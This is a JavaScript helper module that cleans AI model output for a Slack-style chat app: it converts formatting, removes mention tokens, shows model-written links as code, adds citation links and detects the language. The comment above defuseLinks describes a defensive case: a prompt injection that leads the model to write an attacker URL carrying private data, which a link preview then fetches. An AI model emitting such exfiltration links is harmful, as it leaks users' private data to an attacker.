// Text helpers for model output: Slack-style mrkdwn normalization, token sanitizing, citations, language detection.
const cx = require('./context');

// The model may write Markdown; Bizmerk renders Slack mrkdwn (*bold*, _italic_, ~strike~).
function toMrkdwn(s) {
  return String(s || '')
    .replace(/^#{1,6}\s+(.+)$/gm, '*$1*')
    .replace(/\*\*([^*\n]+)\*\*/g, '*$1*')
    .replace(/__([^_\n]+)__/g, '_$1_')
    .replace(/^(\s*)[*+]\s+/gm, '$1• ')
    .replace(/\[([^\]\n]{1,200})\]\((https?:\/\/[^\s)]+)\)/g, '<$2|$1>');
}

// Never let model output ping people (<!here>, <!channel>, <@user>, user groups) or embed conversation tokens:
// user tokens become plain @names, everything else except http(s) links is dropped.
// `names`: Map userId -> display name preloaded with userNames() (the replace callback has to be synchronous).
async function userNames(s) {
  const names = new Map();
  for (const m of String(s || '').matchAll(/<@([^<>|\s]{1,120})>/g)) if (!names.has(m[1])) names.set(m[1], await cx.userName(m[1]));
  return names;
}
function sanitizeTokens(s, names = new Map()) {
  return String(s || '').replace(/<([@#!])([^<>|\s]{1,120})(?:\|([^<>]{0,200}))?>/g, (all, sigil, id, label) => {
    if (sigil === '@') return `@${label || names.get(id) || 'usuario'}`;
    if (sigil === '#') return label ? `#${label}` : '';
    return '';
  }).replace(/<(?!https?:\/\/)([^<>]{0,300})>/g, '$1');
}

// Links the model writes are shown as code, never as links: the server would fetch them for a preview by itself
// (zero-click exfiltration: a prompt injection makes the model write https://attacker/?d=<private data>), and a
// reader could be tricked into opening a disguised one. Our own citation links are added afterwards (linkCitations).
const LINK_RE = /<(https?:\/\/[^|<>\s]+)(?:\|([^<>]*))?>|\bhttps?:\/\/[^\s<>"'`]+/gi;
function defuseLinks(s) {
  return String(s || '').split(/(```[\s\S]*?```|`[^`\n]*`)/g).map((part, i) => (i % 2 ? part : part.replace(LINK_RE, (all, url, label) => {
    let u = url || all;
    let tail = '';
    if (!url) { const m = /[)\].,;:!?'"»]+$/.exec(u); if (m) { tail = m[0]; u = u.slice(0, -tail.length); } }
    const l = String(label || '').trim();
    return `${l && l !== u ? `${l} ` : ''}\`${u}\`${tail}`;
  }))).join('');
}

// Model output -> safe Bizmerk text. Async: mentioned people's names are looked up first.
async function clean(s) {
  const md = toMrkdwn(s);
  return defuseLinks(sanitizeTokens(md, await userNames(md))).replace(/\n{3,}/g, '\n\n').trim();
}

/**
 * Turn [n] / [n, m] citations into links to the cited messages. Unknown numbers are removed.
 * Returns {text, cited: sources actually cited (in order of first use)}.
 */
function linkCitations(text, sources, base = '') {
  const byN = new Map(sources.map((s) => [s.n, s]));
  const cited = [];
  const out = String(text || '').replace(/\[(\d{1,3}(?:\s*[,;]\s*\d{1,3})*)\]/g, (all, list) => {
    const ns = list.split(/[,;]/).map((x) => Number(x.trim())).filter((n) => byN.has(n));
    if (!ns.length) return '';
    return ns.map((n) => {
      const s = byN.get(n);
      if (!cited.includes(s)) cited.push(s);
      return `<${base}${cx.permalink(s.channelId, s.messageId, s.parentId)}|[${n}]>`;
    }).join('');
  });
  return { text: out, cited };
}

// Quick es/en detector (stopword votes + Spanish-only characters).
const ES = new Set('de la que el en los del se las por un para con una su al lo como más pero sus le ya o este sí porque esta entre cuando muy sin sobre también me hasta hay donde quien desde todo nos durante todos uno les ni contra otros ese eso ante ellos e esto mí antes algunos qué unos yo otro otras otra él tanto esa estos mucho quienes nada muchos cual poco ella estar estas algunas algo nosotros mi mis tú te ti tu tus ellas nosotras vosotros os mío mía tuyo suyo es son está están fue hola gracias buenos días tenemos puedes puedo necesito'.split(' '));
const EN = new Set('the of and to in is it you that he was for on are with as i his they be at one have this from or had by not word but what some we can out other were all there when up use your how said an each she which do their time if will way about many then them would write like so these her long make thing see him two has look more day could go come did my sound no most number who over know than call first people may down side been now find any new work part take get place made live where after back little only round man year came show every good me give our under name very through just form much great think say help low line before turn cause same mean differ move right boy old too does tell sentence set three want air well also play small end put home read hand port large spell add even land here must big high such follow act why ask men change went light kind off need house picture try us again animal point mother world near build self earth father hi thanks please meeting tomorrow today'.split(' '));
function detectLang(text) {
  const s = String(text || '').toLowerCase();
  const words = s.match(/[\p{L}]+/gu) || [];
  let es = /[ñ¿¡áéíóú]/.test(s) ? 2 : 0;
  let en = 0;
  for (const w of words) { if (ES.has(w)) es++; if (EN.has(w)) en++; }
  if (!es && !en) return null;
  return es >= en ? 'es' : 'en';
}

const LANG_NAME = { es: 'español', en: 'inglés' };

module.exports = { toMrkdwn, sanitizeTokens, userNames, defuseLinks, clean, linkCitations, detectLang, LANG_NAME };
